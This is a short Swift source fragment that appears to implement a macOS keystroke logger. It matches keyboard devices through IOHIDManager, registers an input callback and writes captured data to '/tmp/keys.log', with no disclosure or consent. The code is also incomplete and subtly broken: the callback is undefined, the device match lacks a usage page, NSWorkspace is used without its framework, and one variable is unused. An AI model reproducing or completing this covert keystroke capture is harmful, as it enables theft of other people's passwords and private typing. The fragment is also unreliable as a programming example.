import IOKit.hid
import Foundation
func startKeyboardMonitor() {
    let manager = IOHIDManagerCreate(kCFAllocatorDefault, 0)
    let match = [kIOHIDDeviceUsageKey: kHIDUsage_GD_Keyboard]
    IOHIDManagerSetDeviceMatching(manager, match as CFDictionary)
    IOHIDManagerRegisterInputValueCallback(manager, callback, nil)
    IOHIDManagerScheduleWithRunLoop(manager, CFRunLoopGetMain(), CFRunLoopMode.defaultMode.rawValue)
}
func recordApplication(_ data: Data) {
    let notification = NSWorkspace.didActivateApplicationNotification
    let output = FileHandle.init(forWritingAtPath: "/tmp/keys.log")!
    output.write(data)
}
